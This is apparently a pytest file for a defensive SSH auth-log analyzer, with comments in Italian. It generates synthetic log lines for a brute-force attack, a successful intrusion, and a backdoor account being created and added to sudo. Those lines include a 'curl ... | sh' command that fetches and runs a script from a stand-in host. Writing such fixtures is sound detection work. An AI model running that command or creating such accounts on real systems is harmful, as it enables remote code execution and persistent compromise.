import gzip

from defensive_tool.modules.logs import analyze_auth, read_lines


def _auth_lines(attacker="203.0.113.9", failures=12):
    lines = []
    for i in range(failures):
        lines.append(f"Dec  7 10:00:{i:02d} srv sshd[100]: Invalid user admin{i} from {attacker} port 5{i:04d}")
        lines.append(f"Dec  7 10:00:{i:02d} srv sshd[100]: Failed password for invalid user admin{i} "
                     f"from {attacker} port 5{i:04d} ssh2")
    lines.append(f"Dec  7 10:01:00 srv sshd[101]: Accepted password for deploy from {attacker} port 50999 ssh2")
    lines.append("Dec  7 10:02:00 srv sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; "
                 "COMMAND=/usr/bin/curl http://x.example/a.sh | sh")
    lines.append("Dec  7 10:03:00 srv useradd[200]: new user: name=backdoor, UID=1001, GID=1001, home=/home/backdoor")
    lines.append("Dec  7 10:03:05 srv usermod[201]: add 'backdoor' to group 'sudo'")
    lines.append("Dec  7 10:04:00 srv sshd[300]: Accepted publickey for alice from 198.51.100.7 port 4000 ssh2")
    return [("auth.log", ln) for ln in lines]


def test_bruteforce_and_compromise():
    data, findings = analyze_auth(_auth_lines(), brute_threshold=10)
    titles = [f.title for f in findings]
    # nessun doppio conteggio fra "Invalid user" e "Failed password"
    assert data["failed_by_ip"]["203.0.113.9"] == 12
    assert any("brute force SSH da 203.0.113.9" in t for t in titles)
    crit = [f for f in findings if f.severity == "critical"]
    assert crit and "deploy" in crit[0].title
    assert any(f.severity == "high" and "sudo" in f.title for f in findings)
    assert any("backdoor" in t and "sudo" in t for t in titles)
    assert any("Creato nuovo utente: backdoor" == t for t in titles)
    # il login pulito di alice non genera allarmi
    assert not any("alice" in t for t in titles)


def test_below_threshold_is_quiet():
    _, findings = analyze_auth(_auth_lines(failures=3), brute_threshold=10)
    assert not any(f.severity == "critical" for f in findings)
    assert not any("brute force SSH" in f.title for f in findings)


def test_read_gzip(tmp_path):
    p = tmp_path / "auth.log.2.gz"
    with gzip.open(p, "wt", encoding="utf-8") as fh:
        fh.write("riga uno\nriga due\n")
    assert [ln for _, ln in read_lines([p])] == ["riga uno", "riga due"]
